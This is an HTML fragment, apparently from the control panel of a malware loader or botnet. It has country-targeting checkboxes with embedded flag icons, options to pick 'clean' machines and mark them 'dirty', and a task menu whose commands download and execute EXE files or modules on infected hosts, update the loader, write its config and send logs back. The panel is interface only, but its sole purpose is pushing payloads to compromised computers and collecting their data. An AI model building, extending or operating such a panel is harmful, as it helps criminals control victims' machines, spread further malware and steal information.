 <img src=data:image/gif;base64,R0lGODlhEAALANUAAKqqqpqv2fHx8e1kVsTS7Vd7xenp6vSIft7e3viVjNTU1NgAALTF57zL6WaHzOpqXe7u7qG13ebm5uTk5O52arLD5aa53vN+cvf396q94e4JAHKS0uQAAOpXSfFwZMHP68/Pz/BqXMYAAK+/48wAAOxuYvN3a+lmWutdT+hSQ+ZNPvT09Lu7uxdHpfj4+LfI5+xeUOzr60Rsu+Li4p+fn2+P0aa54LOwsK6/5CxXsK7A5Ojo6O3t7evr6+zs7HOV0yH5BAAAAAAALAAAAAAQAAsAAAaLwJ/wt0EgFAoQSKPhOH+E6MeFqa5WicThwIG+GBWer2cwSC4mz2Gx+YB1kN7YnA5dFrVPBZeB8GIGOxIeIQMUCw4NfDYCfjxkhTCHDi8ZFhGNY4IDKB0lJAUvlwEQmhITnSkPoBURAQE+gaczHSkqJyIyI5YRYrISJQ8nA7k5xi0sLDcAADQkJCLRQQA7>&nbsp;FR</label>
 </nobr><td><nobr>
 <input id=fiPT type=checkbox name=taskCountries[PT] value=1>
 <label for=fiPT>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAALa6Q1qbWvKtR/QtLO5zVvQcHPUyMpu0UWqlauipNflXVwA2AOHJNXSsdPUkJPU8POUAAPdLS0mRSfxjY1KVUj2HPesAAP1ra/ZERPITE/QAAMnIVPwAAPENDQAUAHuwe/k8Pfc3NuAAAHiueOqDdvXb1M7IT/nBUdnCPP1wcWmiXNbo+lORRfU8Nud4XPBBMEGRNO7d3e18TmCfYfM1KfRnTOLQV+66NvtTR/C4PUSORPpCQuppKubQ1N0AAABNACH5BAAAAAAALAAAAAAQAAsAAAaOwJ9wyClyNEiNxfL7fEajRupymUwU2AjzM1MdNicBbgcKGQba3yhgsxFqAkH57MBAfo3ARlbqEXItdAUPdw0UJjIxKy43LwMOBYMQCwgUBwAuJAwMj5EZIZMIEiwAKAkJPJAFGRkGIpQ6FRUwAzSqGR0dA68zAQEUFBEYGA8hZgMDPgsezMxLENAiIj7UQQA7>&nbsp;PT</label>
 </nobr><td><nobr>
 <input id=fiJP type=checkbox name=taskCountries[JP] value=1>
 <label for=fiJP>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAPk7O/b29vj4+O/v79PT0+3t7evr6/cvL/g2NuXl5dfX1+fn5/YqKunp6d3d3dXV1dvb2/tGRt/f3/g1NfYrK/g0NPxVVdnZ2fk8POHj4vxLS/pISPUkJPf19fehofUqKvpBQffW1vR9ffT19f2qqtHR0fVVVfZbW/v8+/STk/27u/W7u/39/vmWlfqvr/zp6ft5efx+f/v7+/T09PHx8c/Pz/n5+fr6+vf39/z8/P39/fLy8vPz8/7+/vX19f///yH5BAAAAAAALAAAAAAQAAsAAAaLQJ9QyOPRBoOCobFIZHy/X2/K0uVysptNgJNApz2dKgZzbXEBnMMH1pE0ERCmhfYFIOzwyxIHIBAhPjM+CjxhOSF9CAcUKzM8Iw80VigvGwATBwwfITw7MwQ0WFktFZocIp47PAQDOTdaOB4nJik0OzS3NQVZNmcdHYKqOzVLTRkSDhAXCg8EJTXRQQA7>&nbsp;JP</label>
 </nobr><td><nobr>
 <input id=fiCA type=checkbox name=taskCountries[CA] value=1>
 <label for=fiCA>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAPXs7e7u7vKEieqHiPF6eulpbOcTG/r6+vA8Qumsq/39/ezj5PWQlPX19fLy8tkAANtESeRFR9gkKNw3OupeX/ijp+hdY+5zdqYAALgAAOvr6+59gckAANUZGe1uc95NU+ZOVOsoLMvLy8TExO1lZuVhZu4wOdtVWeJsbepYWPFLU+y9vukfJ95qa9TU1PXQ0/eeou7Ozb+/v/P19fSLkOpSXdsrL+jd2/SWmPWZnuJVW/j3+OjAwd8yN+E9QPT09CH5BAAAAAAALAAAAAAQAAsAAAaVQBUCEfoZjQ5H4MHkmCoVnGIKABwOu8LFw0FUGJvpYbCZNRoRUMFZoREUrxiJwls5fJFSxgQTXA5aHgUlEA49PhYZITkCHmMpFjURLQE2EzoZLDgbJAcAKCAgJwsBEj0fGQYMFxQ7DQAJCaQaHTYfGA80HikNPw43s7QSELgCGwW9SgHLGhMQxEwPHC4i1SPXMhjaGEEAOw==">&nbsp;CA</label>
 </nobr><td><nobr>
 <input id=fiSE type=checkbox name=taskCountries[SE] value=1>
 <label for=fiSE>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAEaOsv7jdQAAMvnUO/PJGzOCqSx8pBlsovXMI+WLAFydvWulw0yStf29APXRPfjSNRJpnRxxoDN9qQAkbOybADmFqz2Jrg1plgAJVvrWQEOLsGaiwCV5ogAAQ/3bUfvXRvbOK3uwyv7dWffQL1iZuWCfvgAwdP3cVAAAIfzZSwAZY/zaT3muyfbPMv3BAAATXffWS+2hAFOWtyN3of3cU/jYUFCTrvnZVViWwwBBf1ybu/LHFP3icPvZSTCAqABDgSH5BAAAAAAALAAAAAAQAAsAAAaMwJ/w52o0TKbJRPXCYDq/UIgVCPAWi01JR5IxoKGSQnTyMAAaS8VnAHRyLAWunLKl1waOpuMKkD0pHxkDDyMgCAgOCQ0BNCuBg4WHCASKDTwrPYKEhpQEOy0JJgtnkWwcEQcQEBIdExsAFpwGMxEREBcXBigTYiQ3NTBoFRUFbLtMTjEUFB0CzyjR0UEAOw==">&nbsp;SE</label>
 </nobr><td><nobr>
 <input id=fiBR type=checkbox name=taskCountries[BR] value=1>
 <label for=fiBR>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAANjl+KTUGWSuZPb2KWKxVAArAGVq6fT0HajZVEWcRfz8Unu7e1OjU0N2+miwafz8SgBYABqDGl+rXwBEACaKJi9r97XiawASADuUOzly+TWSNfv7RKnA9TaKNna4doC+gEygTLnV96zG62+0b3a3O1uoW36f2Xd344+UszCQL83KpvjvNvnwOlyD6W1zqnOa+bDhQjeXFJ7SMTmkNK7dQ5XKc/bySa2sof3zUT+YQPXtRPTpHy1g9/z8WgBjAAAAACH5BAAAAAAALAAAAAAQAAsAAAaMQJ9QCClCJshJYen7OBcLj8XicAgkJUahacUqeopNIofRMC7NKwJ3ajQMK5kmBUIvCAqFCgAQZVwDAxQJFxA1eQ8tDS8cISYDBwckPxAeBA8bKBkNFRw3kTEdhSMMIDQsBjw8BjsBEREYPxMjIAkJMwM2OgcUrxEasl1ZDDQwY2QawEhLSxfOP9DRP0EAOw==">&nbsp;BR</label>
 </nobr><td><nobr>
 <input id=fiTR type=checkbox name=taskCountries[TR] value=1>
 <label for=fiTR>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAPiHh/tJSfz09PU8POwAAPyysvQAAOUAAPdLS/ZDQ/pGRv5dXf56evk8PfITE/cxMf52dvx+fvIuLvQgIPlRUf2envlUVfphYf5xcv1ubvENDfpAQPUlJfoAAP5ZWfjk5Pk7OvpxcfMZGfxqavxmZvpdXfQfH/g3N/MyMuAAAPYsLPzk5Pf19fe3t/3p6flYWPuioveMjPQ2NvjY2PViYvXR0f1TU/xVVfM1Nfy/wPtlZfbv7/fX190AAP0AAP8AACH5BAAAAAAALAAAAAAQAAsAAAaQwJ/w5yv6Oh2D0kAg/CIMBgSCyYx0l9LLgnBGFgtPpXJTbBqnh6r7DBdcq1wAreYkDj6GhyGIKEINHwkqHBMDeBg2OQJmIB8sOzQmIoc+GRQwAiEgFy0RNRMiDjIHHSMBCgUfMzwPHJMODigpHSSNADGusBoaEikGOloWFAgKCQMyOCgSEj1LTdAH0ikpPdZBADs=">&nbsp;TR</label>
 </nobr><tr><td><nobr>
 <input id=fiNL type=checkbox name=taskCountries[NL] value=1>
 <label for=fiNL>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAAABdP7+/jRusgAhj/picxZYp/UAAPLy8vr6+vj4+Pb29v56iVqKw/1da0V7ujpytSpmrusAAGSSx/pCUftUZP11gwAAR/96hgAAWe7v7yFgq0J3tw1Rokt/vAAAPFCCv1SFwS9qrtHR0fk8Tf6CkdXV1ftqevcxQvg3Rz52uPxMWvVWavZabv8VMflXaP5ZZ3eezv6XpC5qsvYsPPv7+/pQX/5/j/htfvlIV/T19fxwgPX19fz8/P0AAPT09P8AACH5BAAAAAAALAAAAAAQAAsAAAaFwJ/w1ysWDUhkJPJbLC6Vis5kIhAaLkqNeWk0XloVbjJCnWa4SCtGsjmltyqBtbpFDoE8j0dDIBIJCjs+OyUZenx+gII+Bzkih3t9f4GDBwc+IgMwDCAfHQ4bDwIhEBAaGxYAEg4pozKnGgUFHBwhHqsMnZ+hrgKkELgAwxjFxRbIHsoeQQA7>&nbsp;NL</label>
 </nobr><td><nobr>
 <input id=fiNO type=checkbox name=taskCountries[NO] value=1>
 <label for=fiNO>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAAAPrmWV3fT09O1kYfr6+u9ta/J8etQAAAZW0Pf39+IxL3ql5Orq6pS46+MtK+tNS+1eXL0AAN0XFM0AAOtUUtoAAOlEQ/Ly8uVFQ+dMSmua4MQAAG+d4eInJOg/Pec6N+tJR+A1MuAhH98cGbUAAOU0MXej5Pz8/OQ3NVeM2V2Q2+taV9wSD+I7OehQTuZJRu5oZk6F1t4uLPBhX+RAPfBycdoOC36o53Of4+IpJvj4+Pn5+bEAAP7+/uEAAP39/SH5BAAAAAAALAAAAAAQAAsAAAaVQJ+wh/hVjpWDcsL0GQy9Rq9WKMAGkBXFtXHOercf5QGyeD4lR6ZrgPQWP7IZ7chhIr9e72c6EQg7OgkJAoUMCA0LJjgcGgEBKikpMTEBAD8/JyccgIKEhRcXDBUFDwQaOygKDh0iIxIsISQVMBYEATqrra8sNgo8B1g7CzoZLxg0LSghCjLABxMXAAwbEdYRJCQ820EAOw==">&nbsp;NO</label>
 </nobr><td><nobr>
 <input id=fiGR type=checkbox name=taskCountries[GR] value=1>
 <label for=fiGR>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAADxkzwAFq9PT1cLN7KK05LrG6vn5+u7w9r7J6rTB5fDw8vb2+PHy9DRdzI2i2+nt9eHk7Ymf2ws9xAApvIKa3QAAl42k4fT09U1y1YGDy+3v9put4HuU2i1XyZWo3gAZtLnF5wAAiubp8vj5/Pf4+/P1+uPm8AI1wuLi4vz8/LfE58/X71h2yAo0odLW3fL0973I58jK1gAYodnf8ejq86qwx+zu8vLz+Achqejo7JKm4Jeq4Ki55/39/f7+/v///yH5BAAAAAAALAAAAAAQAAsAAAaNQIlEIBCeJsjPJ8AMSDA/HwYzqpJIi+zLhYr6fL3BAIEogFQJRAb1Bfd0FkuEQuFwHLInGAAolW43DAcaNgcxJxg9KXwADY4NHZENODkpKQaYWQsXFwwKCgwCOytiYggwZipoCTAZLAU8PAQEGxs7HjoODhEbLTMHgw/CNCIiJscQEDVLTQEVz88h0tJBADs=">&nbsp;GR</label>
 </nobr><td><nobr>
 <input id=fiPL type=checkbox name=taskCountries[PL] value=1>
 <label for=fiPL>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAP3u7vxubvU7O/ZKSvQAAOfW1vIuLvhYWfwAAPhgYPENDf38/fIQEPpFRfc1NfcvL/YqKu4AAPUkJOYAAOIAAPQfH/k6OuoAAPtKSfMzM/MZGd8AAPX19fo/P/3x8fIUFPpdXfdPT/hTVPxPT/fp6ftlZe/h4fVDQ/10dPTm5v3v8f6OjunZ2evd3fnr6/vt7ftoaPxqau3f3/Hj4/v7+/j4+N0AAPn5+fb29vr6+vz8/Pf39/39/f/x8f7+/v///yH5BAAAAAAALAAAAAAQAAsAAAaFwJ6w51EBAC8XKZWamWS9389H5fF0OlruVtu1olSfNbvt4nasXnis5e5wHFzBU12Q3XAOp4BYoQIBMCUJIAciIQMnCRMIASMYDR0WDg8QEhUaHw4UCDGQkpSWmB8MGRsIJZGTlZeZDAoGGwSEhogNJwICGRkGBjYEwBHCFxcTExQUGzbLQQA7>&nbsp;PL</label>
 </nobr><td><nobr>
 <input id=fiRU type=checkbox name=taskCountries[RU] value=1>
 <label for=fiRU>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAI2N+PLy/fQtLRgY8889aJyc/vz8/McnVvMWFjAw91VV/ePk7/pbW/xkZCor9oOD9yIi9fr6+vf39/hQUPo9PXR0/t7e6vb29pWV/NJHcOwAAPdERPU7O/MAAEpK/cMcTeUAAD8/9e/v+vM0NL4SRfENDQAA5kZG+0BA+jY29zs7+AAA/U9P/OAAAPg0NG9v/ezs9rMAAOjo8n199dxqjPpERHsAAMoyX/gAALGx/lBP/fUhId0AAP7+/vX1/////yH5BAAAAAAALAAAAAAQAAsAAAaGQJ9QGCiKRDCYTLZY+H6/nrRnqBoiEYnE8pxar1nJZevJFc6YNGD9eMwAplVFodB5TihVKuGAQEJxcyx3eXt9EAMqcS+DeHp8fgMDKSYxNBkZBAQ3NwcHHx8kJDc2OA01FBwuAgI7OwgIJSUCLaYMDBO5GxscHCMjrDwdwxrFxSDILS08zEEAOw==">&nbsp;RU</label>
 </nobr><td><nobr>
 <input id=fiUA type=checkbox name=taskCountries[UA] value=1>
 <label for=fiUA>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAPz8aPn5WerHAPT0HAB4/Fe41/n5PN62ACij9kay+2nC/Pv8S/v7RPPzNFG3/OK9AHLG/gBo9fLyE3rJ/wBD6Uuy0/f3RPX1O2vB3kyz9/LyLl2+/vLVAGK93EKv+fHxDfreAPbaADyu+QCC/ku2/Der+Pj4NPf3L/b2KvX1JFS6/Vm8/jGp9wBX7z6rz3DE4Pj4TkOu0SCf9ABd8S6n9wCRx4rQ5z+t9f3hAGG++wBPmXfI/lq6+u7PAFi7/gCF/yH5BAAAAAAALAAAAAAQAAsAAAaFwJ/wNxoRjoSIctZqjSbQHQSiqOZ4PEeG8ptsNiuVg5TwiEos2vYJFpPNaATCQyHsfO7ymSaX3Sg1Ni8YGB0dBYgVFTEuBTo4AAsLDAYGJicoKQMDEg0PIJGUlpianJ2fAKKXmZsSHx8aByEAAbUwMBYWFxcNDRqxIRwcPcQCxg/IB8oHQQA7>&nbsp;UA</label>
 </nobr><td><nobr>
 <input id=fiCN type=checkbox name=taskCountries[CN] value=1>
 <label for=fiCN>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAKsAAO2TSLkAAOZhYd02NfvkXO6HedgyMu+YWdMTE+FFRc0AANsvL95AQNorK9YuLuFQUNglJeNYWOZYVvbPUdcgINENDd9KSulvbt1FRdYfH/rceOFOTto6Ot46OuBCQtUZGcIAAOhqavXMS+RdXZ4AANg2NuNKSdwxMeA/P+RSS+dcWeRPT+hmZv3zX+p/R/CbVPKld/W/ce2JUPGoUds9Pd48PO1/e+NUVOpyc+x5duVFANUAANMAAKEAAMcAACH5BAAAAAAALAAAAAAQAAsAAAaLQB6vJ9wtjovfLxQSCHi3jSG2kWFErQFJguMIehtXYQWjBBQfGwHluHwNBQSONnql145IBtDTTSYzIwF3DHkVDXw5OCwqAQ0eBIURGiAdAAsYLCcKj5F5lAkmPgsimymQkqAWB6MtCqeekyAJFhYPPj9aXBAXGQ01HSYHDw8lS01OAgDLAD4+JSU+QQA7>&nbsp;CN</label>
 </nobr><tr><td><nobr>
 <input id=fiBY type=checkbox name=taskCountries[BY] value=1>
 <label for=fiBY>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAPMYGP1bW+kAAFS8VC2qLRahFvxLS/cwMPUAAP1hYfUjI/YrKzyyPAA5AP98fESvPf1UVDGlKvdMTP1ra/3q60i0RgBXAPpBQfx1dPk7PPU9PQBHAPtGRhuZEjSsNP719f6kpPc2Ng2dDf7t7f1RUe9bU/+zszyqNP/f3/s1O/1PUOlwZvf08ufz5//5+fXn6SGnISyjJCGdGfhTU/tXVyegH/rz8v/x8fnp6zSwNMvjy/ZERDmnMQAtAP0AAP8AACH5BAAAAAAALAAAAAAQAAsAAAaGwE8C9fMZjYhkUiD4uRwOjHQySSQCtJlEcDONAgEIycC5ZEKHxfYnDI/L57RiJ6CARhAV2YxeKBQaAj4fNHpwfX8AgXYUe3F+CgAAIQIpNiUVDw8nPBExNTIdHTw9OBgtDAw5BAQwMAUFIiIEDQgsKwO5FbupHh6sPS8COhbFG8cNyT3LPUEAOw==">&nbsp;BY</label>
 </nobr><td><nobr>
 <input id=fiKZ type=checkbox name=taskCountries[KZ] value=1>
 <label for=fiKZ>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAHnX6Hvc/HTa/HnQz1TN9Y/i/lvR+NjkqqfMiACL5QCY6mrU9vDjiI7Xz6fVqgC7/cPPbVrN8w7D/szclfjTONPQWzvE8gCt84ve9gCF3wCl78TYjUzL9G3Z/HXY9uzeeAC1+mLV+uvVU0bI8wCA3QCx90HG8pfPqWHN4dThoV/P9XDX93HY+PrVQ7zTiK/RkXDR5r7XlGTS9XjHsmnW+4vLrILNu9+/AJ/Sp9/KOOfPRoepA4HX4V7O56rJeAO//yH5BAAAAAAALAAAAAAQAAsAAAaTwN9NQvw9HiBQ6cLUaH6MQ2FawFgDAY9npfgdsAGBoBFzLAwGwqJ7mIQFrE1LhCPY11CxwAMQUSgVPRwcMgkPDBMdPDwOLhQ6CDUcIyqGKR0dAA0QAyc2Az4jJhEZICkbNCEDLxAVCDk+JhakIB8ht2koCD4zFr4EGSUfblsLCzAwKhERdiQXOxdOCtMJ1RnXJCRBADs=">&nbsp;KZ</label>
 </nobr><td><nobr>
 <input id=fiMIX type=checkbox name=taskCountries[MIX] value=1>
 <label for=fiMIX>
 <img src=data:image/gif;base64,R0lGODlhEAALAOYAAAAAAP////Tz9N7d3tDP0KinqOzs7d3d3tzc3eXm5tDR0c/Q0PLz8t3e3eXl5N/f3vPy8ubl5eHg4Pj4+Pb29vX19fT09PPz8/Ly8vHx8fDw8O/v7+3t7ezs7Ovr6+rq6unp6ejo6Obm5uXl5eTk5OPj4+Li4uHh4eDg4N/f397e3t3d3dvb29ra2tnZ2djY2NfX19bW1tXV1dTU1NPT09LS0tHR0dDQ0M7Ozs3NzczMzMvLy8rKysjIyMXFxcPDw8DAwL29vbq6ure3t7S0tLGxsa6urqysrKqqqqmpqaenp6ampqWlpaSkpP///wAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACH5BAEAAE4ALAAAAAAQAAsAAAepgCIkJigqCC0uMDIzNDU2NzcOExQXGRsdHyEiIyUmJxJCJRQWGBsGmZwnKA8NK0MmFRAaHKglhSssLS1EJwIZAB4AESUABwAtADAxRSgMAB0AIgAoACwuAIs0Rim/HiEjACoA1zMACjdHKrMfIrYrLTAzNgs4OUkqlyAJJiksLzI1COTQwUPJig3eRpwYAE8ejh08ejBZ4eMHkCBChhApYuQIkgJLmjQJBAA7>&nbsp;MIX</label>
 </nobr></table></td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Only for clean</td>
 <td class=td_col_list width=70%><input type=checkbox name=tOnlyForClean value=on></td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Mark as dirty</td>
 <td class=td_col_list width=70%><input type=checkbox name=tMarkAsDirty value=on></td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Executions/Count</td>
 <td class=td_col_list width=70%><input name=tCount type=text value></td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Confirm execution</td>
 <td class=td_col_list width=70%><input type=checkbox name=tConfirm checked value=on></td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Command</td>
 <td class=td_col_list width=70%>
 <select class=form name=tasktype id=tasktype>
                            <option value=DownloadRunExeUrl selected>Download and execute EXE</option>
                            <option value=DownloadRunExeId>Download from server and execute EXE</option>
							<option value=DownloadRunModId>Download and run MODULE</option>
                            <option value=DownloadUpdateMain>Download and update loader EXE</option>
                            <option value=WriteConfigString>Write to the config</option>
							<option value=SendLogs>Send logs</option>
                        </select>
 </td>
 </tr>
 <tr id=taskiface><td class=td_col_zag width=30%>Link/Url<td class=td_col_list width=70%><input name=tTaskLink type=text size=50 value></tr>
 <tr><td>&nbsp;<td><input type=submit value=Add name=fAdd></tr>
 </table>
 </form></div>
</div>